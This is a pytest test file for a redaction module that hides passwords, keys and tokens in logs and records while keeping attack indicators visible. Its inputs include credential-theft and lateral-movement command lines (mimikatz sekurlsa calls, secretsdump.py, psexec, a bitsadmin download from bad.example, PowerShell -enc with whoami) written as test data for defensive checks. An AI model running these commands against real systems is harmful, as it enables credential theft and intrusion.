"""Passwords and keys stay on this side. An attacker must not be able to use that to hide an attack."""
from __future__ import annotations

import json

import pytest

from app.hiding import Hidden, hide, hide_text

JWT = "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9." + "a1" * 200 + "." + "Zz9" * 20
PEM = "-----BEGIN RSA PRIVATE KEY-----\nMIIEowIBAAKCAQEA7\nabc+/=\n-----END RSA PRIVATE KEY-----"
P, K, T = "[password hidden]", "[key hidden]", "[token hidden]"


HIDDEN = [
    (r"net use \\srv\c$ S3cr/et! /user:admin", rf"net use \\srv\c$ {P} /user:admin"),
    (r"net.exe use Z: \\srv\share /user:corp\bob S3cret", rf"net.exe use Z: \\srv\share /user:corp\bob {P}"),
    ("net user bob S3cret /add", f"net user bob {P} /add"),
    (r'C:\Windows\System32\net1.exe user "bob b" "S3 cret" /add', rf'C:\Windows\System32\net1.exe user "bob b" "{P}" /add'),
    ("cmdkey /add:srv /user:bob /pass:S3cret", f"cmdkey /add:srv /user:bob /pass:{P}"),
    (r"psexec.exe \\srv -u bob -p S3cret cmd", rf"psexec.exe \\srv -u bob -p {P} cmd"),
    ("schtasks /create /tn x /ru bob /rp S3cret /tr a.exe", f"schtasks /create /tn x /ru bob /rp {P} /tr a.exe"),
    ("sshpass -p S3cret ssh -p 22 bob@srv", f"sshpass -p {P} ssh -p 22 bob@srv"), ("sshpass -pS3cret ssh srv", f"sshpass -p{P} ssh srv"),
    ("mysql -u root -pS3cret -P 3306 db", f"mysql -u root -p{P} -P 3306 db"),
    ("curl -u bob:S3cret https://x.example/a", f"curl -u bob:{P} https://x.example/a"), ("curl --user 'bob:S3cret' x", f"curl --user 'bob:{P}' x"),
    ("git clone https://bob:S3cret@git.example/r.git", f"git clone https://bob:{P}@git.example/r.git"),
    ('ConvertTo-SecureString "S3cret" -AsPlainText -Force', f'ConvertTo-SecureString "{P}" -AsPlainText -Force'), ("ConvertTo-SecureString -String 'S3cret' -Force", f"ConvertTo-SecureString -String '{P}' -Force"),
    ("Server=db;User Id=sa;Password=S3cret;Database=x", f"Server=db;User Id=sa;Password={P};Database=x"), ("app --password S3cret --verbose", f"app --password {P} --verbose"), ("DB_PASSWORD=S3cret ./run", f"DB_PASSWORD={P} ./run"),
    (r'{\"password\": \"S3cret\", \"a\": 1}', None), ('{"password": "S3cret", "a": 1}', f'{{"password": "{P}", "a": 1}}'),
    ("dbPassword=S3cret x", f"dbPassword={P} x"), ("MYSQL_ROOT_PASSWORD: S3cret", f"MYSQL_ROOT_PASSWORD: {P}"),
    ("sc config svc obj= bob password= S3cret", f"sc config svc obj= bob password= {P}"),
    ("api_key=abcd1234efgh", f"api_key={K}"), ("aws_secret_access_key = wJalrXUtnFEMI/K7MDENG", f"aws_secret_access_key = {K}"), ("client_secret=a/b/c+d==", f"client_secret={K}"),
    ("curl -H 'Authorization: Bearer abcdef1234567890XYZ' x", f"curl -H 'Authorization: Bearer {T}' x"), (f"got {JWT} here", f"got {T} here"), (f"a {PEM} b", "a [private key hidden] b"),
    ("id AKIAIOSFODNN7EXAMPLE used", f"id {K} used"), ("ghp_" + "a1B2" * 9, T), ("xoxb-123456789012-abcdefABCDEF", T),
    ("AccountName=x;AccountKey=" + "Ab1/" * 21 + "==;EndpointSuffix=y", f"AccountName=x;AccountKey={K};EndpointSuffix=y"),
    ("sekurlsa::pth /user:a /ntlm:" + "ab" * 16, "sekurlsa::pth /user:a /ntlm:[password hash hidden]"),
    ("PGPASSWORD=S3cret psql", f"PGPASSWORD={P} psql"), ("ADMINPASSWORD=S3cret", f"ADMINPASSWORD={P}"), ("Passwort: S3cret", f"Passwort: {P}"), ("password%3DS3cret", f"password%3D{P}"),
    ("ConvertTo-SecureString -AsPlainText S3cret -Force", f"ConvertTo-SecureString -AsPlainText {P} -Force"),
    ("[Net.NetworkCredential]::new('a','S3cret')", f"[Net.NetworkCredential]::new('a','{P}')"), ('New-Object Net.NetworkCredential("a", "S3cret")', f'New-Object Net.NetworkCredential("a", "{P}")'),
    (r"reg add HKLM\x\Winlogon /v DefaultPassword /t REG_SZ /d S3cret /f", rf"reg add HKLM\x\Winlogon /v DefaultPassword /t REG_SZ /d {P} /f"), ("Set-ItemProperty -Path x -Name DefaultPassword -Value S3cret", f"Set-ItemProperty -Path x -Name DefaultPassword -Value {P}"),
    ("7z a -pS3cret o.7z x", f"7z a -p{P} o.7z x"), ("rar a -hpS3cret o.rar x", f"rar a -hp{P} o.rar x"), ("winrs -r:srv -u:bob -p:S3cret cmd", f"winrs -r:srv -u:bob -p:{P} cmd"),
    ("openssl pkcs12 -in a.pfx -passin pass:S3cret -passout pass:S3cret", f"openssl pkcs12 -in a.pfx -passin pass:{P} -passout pass:{P}"), ("openssl rsa -pass pass:S3cret", f"openssl rsa -pass pass:{P}"), ("openssl enc -aes-256-cbc -k S3cret -in x", f"openssl enc -aes-256-cbc -k {P} -in x"),
    *[(f"{w}{sep}S3cret x", f"{w}{sep}{P} x") for w in ("contraseña", "Contrasena", "clave", "mot de passe", "senha", "parola", "wachtwoord", "hasło", "Lösenord", "пароль", "ПАРОЛЬ", "密码", "パスワード", "비밀번호", "كلمة المرور", "şifre") for sep in ("=", ": ")],
    ("密码：S3cret", f"密码：{P}"), ("DB_senha=S3cret", f"DB_senha={P}"), ("contrasen\u0303a=S3cret", f"contrasen\u0303a={P}"), ('{"пароль": "S3cret"}', f'{{"пароль": "{P}"}}'),
    ("az login -u bob -p S3cret", f"az login -u bob -p {P}"), ("docker login -u bob -p S3cret reg.example", f"docker login -u bob -p {P} reg.example"),
    ("psexec.py corp/bob:S3cret@srv", f"psexec.py corp/bob:{P}@srv"), ("secretsdump.py -just-dc bob:S3cr@t@srv", f"secretsdump.py -just-dc bob:{P}@srv"),
    ("openssl passwd -6 -salt ab S3cret", f"openssl passwd -6 -salt ab {P}"), ("openssl passwd S3cret", f"openssl passwd {P}"), ("bitsadmin /setcredentials job1 SERVER BASIC corp\\bob S3cret", f"bitsadmin /setcredentials job1 SERVER BASIC corp\\bob {P}"),
    ("jdbc:oracle:thin:scott/S3cret@//db:1521/x", f"jdbc:oracle:thin:scott/{P}@//db:1521/x"), ("url=jdbc:oracle:oci:scott/S3cret@db", f"url=jdbc:oracle:oci:scott/{P}@db"), ("sqlplus -s scott/S3cret@db @run.sql", f"sqlplus -s scott/{P}@db @run.sql"),
    (PEM.replace("\n", "\\\\n"), "[private key hidden]"), ("password=S3cret@corp.com", f"password={P}"), ("sk-" + "aB3" * 12, K),
]


@pytest.mark.parametrize("text,shown", HIDDEN)
def test_the_value_is_hidden_and_the_rest_stays(text, shown):
    out = hide_text(text)
    assert "S3" not in out and (shown is None or out == shown)
    assert hide_text(out) == out  # a second pass finds nothing


@pytest.mark.parametrize("text", [
    "openssl passwd -6 -in list.txt", "openssl passwd -salt ab", "bitsadmin /transfer job1 http://bad.example/a.exe C:\\x\\a.exe", "jdbc:oracle:thin:@//db:1521/x", "sqlplus / as sysdba", "sqlplus /@db", "sqlplus -s bob @a/b.sql",
    "ssh -p 22 bob@srv", "mkdir -p /opt/a", "docker run -p 80:80 nginx", "net user bob /delete", "net user", "net user bob * /add", r"net use Z: \\srv\share", "net start spooler", "password policy changed", "The password expired.",
    "sha256=" + "ab" * 32, "ab" * 32, "tar -p x", "PWD=/home/bob", "mysql -u root -p", "curl -u bob https://x.example", "net use", "Password:", "token: elevated", "the internet user bob was seen", "https://x.example:8443/a@b", "PasswordLastSet: ",
    "tests pass: 12", "Password: required", "Password: expired.", "Token: S-1-5-21-1004336348-1177238915-682003330-512", "sk-learn-something-long-package", "bypass=1 compass: north", "docker run -p 8080:80 x", "7z x a.7z -oC:\\out", "reg add HKLM\\x /v Run /d a.exe",
    "From:bob@corp.com mailto:bob@corp.com user:bob@corp.com", "a/b:80 x@y", "az vm list -p x", "la clave del registro", "palabra clave", "parola chiave", "enclave=1", "haslow=1", "mdpx=1", "forgot mot de passe", "Hosts --clave x", "senhas alteradas hoje", "密码已更改", "пароль изменён", "curl -k https://x.example", "openssl s_client -connect x:443", "Password:\nNext line",
    "Bearer of bad news and more words here", "[password hidden]", "password=[password hidden]", "TASK: Build the threat hunt plan", "reset_password", "isolate_host|reset_password",
])
def test_ordinary_text_is_untouched(text):
    seen = Hidden()
    assert hide_text(text, seen) == text and seen.values == 0


@pytest.mark.parametrize("value", [r"C:\Users\Public\a.exe", r"\\evil\share\x.dll", "/tmp/.x/run.sh", "mimikatz", "sekurlsa::logonpasswords", "payload.ps1"])
def test_an_attack_behind_password_stays_visible_and_is_counted(value):
    seen = Hidden()
    text = f"cmd /c password={value} && whoami"
    assert hide_text(text, seen) == text and (seen.kept, seen.values) == (1, 0)
    seen = Hidden()
    assert hide({"password": value}, seen) == {"password": value} and seen.kept == 1


def test_only_one_value_is_hidden_never_the_rest():
    out = hide_text("password=x powershell -enc AAAA; whoami")
    assert out == f"password={P} powershell -enc AAAA; whoami"
    long = "A" * 200 + "REST" * 10
    assert hide_text(f"password={long}") == "password=[password hidden, text continues]" + "REST" * 10
    assert hide_text("x " + JWT).count("a1") == 0  # known formats have no limit


def test_field_names_count_too():
    row = {"UserName": "bob", "Password": "S3cret", "client_secret": "abc", "PasswordLastSet": "2026-01-01", "TokenElevationType": "%%1936", "logon.api_key": "zzz", "nested": [{"pwd": "S3cret"}], "BadPasswordCount": 3, "password": None, "NewPassword": "-"}
    out = hide(row)
    assert out == {**row, "Password": P, "client_secret": K, "logon.api_key": K, "nested": [{"pwd": P}]} and row["Password"] == "S3cret"


def test_the_count_tells_different_values_apart():
    seen = Hidden()
    hide([{"cmd": f"net use \\\\s\\c$ pw{i % 12} /user:a"} for i in range(14)], seen)
    assert (seen.values, seen.different) == (14, 12) and "pw1" not in json.dumps({k: v for k, v in vars(seen).items() if k != "_different"}, default=str)


@pytest.mark.parametrize("text", ["password=" * 5000, "net use " * 5000, "a:b@" * 20000, "-----BEGIN PRIVATE KEY-----" * 2000, "eyJ" + "a" * 100000, '"' * 50000, "https://" + "a" * 100000 + ":",
    "a_" * 50000, "a://" * 25000, "a." * 50000, "eyJaaaaaaaa-" * 8000, "password" + " " * 100000, "password=\"" * 10000, "net user \"" * 10000, "curl -u " * 10000, "aB" * 50000, "Bearer " * 15000])
def test_no_text_makes_it_slow(text):
    import time
    began = time.process_time()
    hide_text(text)
    assert time.process_time() - began < 2


def test_values_in_other_shapes():
    assert hide({"password": 12345678, "Password": ["S3cret", None], "has_password": True, "min_password": 3}) == {"password": P, "Password": [P, None], "has_password": True, "min_password": 3}
    assert hide({"RegistryValueName": "DefaultPassword", "RegistryValueType": "String", "RegistryValueData": "S3cret"}) == {"RegistryValueName": "DefaultPassword", "RegistryValueType": "String", "RegistryValueData": P}
    assert hide({"name": "password", "value": "S3cret"}) == {"name": "password", "value": P}
    assert hide({"registry": {"value": "DefaultPassword", "data": {"strings": ["S3cret"]}}}) == {"registry": {"value": "DefaultPassword", "data": {"strings": [P]}}}
    for same in ({"name": "Run", "value": "a.exe"}, {"field": "x", "value": "password"}, {"password": {"type": "string"}}, {"RegistryValueName": "DefaultPassword", "RegistryValueData": r"C:\Users\Public\a.exe"}):
        assert hide(same) == same


@pytest.mark.parametrize("text", [t for t, _ in HIDDEN] + ["token=", "Bearer ", "password", "reg /v ", "NetworkCredential('", "ConvertTo-SecureString -Force ", "a/b:", "x.py -a ", "-Name password ", "AccountKey=", "sig=", "eyJaaaaaaaa.", "sk-", "BEGIN PRIVATE KEY-----"])
@pytest.mark.parametrize("between", ["", " "])
def test_no_rule_is_slow_on_a_crafted_line(text, between):
    import time
    line = (text + between) * (150_000 // (len(text) + 1))
    for one in (line, text + "a" * 150_000, text + "a1" * 75_000 + " "):
        took = []
        while not took or (took[-1] >= 2 and len(took) < 3):  # a busy machine slows one try down, a slow rule slows down all of them
            began = time.process_time()
            hide_text(one)
            took.append(time.process_time() - began)
        assert took[-1] < 2, [round(t, 1) for t in took]


def test_field_names_in_other_languages():
    assert hide({"contraseña": "S3cret", "Пароль": "S3cret", "密码": "S3cret", "contrasen\u0303a": "S3cret"}) == {"contraseña": P, "Пароль": P, "密码": P, "contrasen\u0303a": P}
    assert hide({"clave": "HKLM", "parola": "x1", "Clave de registro": "Run"}) == {"clave": "HKLM", "parola": "x1", "Clave de registro": "Run"}


def test_an_attack_behind_a_word_in_another_language_stays_visible():
    for text in ("contraseña=mimikatz", r"пароль=C:\Users\Public\a.exe"):
        assert hide_text(text, seen := Hidden()) == text and (seen.kept, seen.values) == (1, 0)
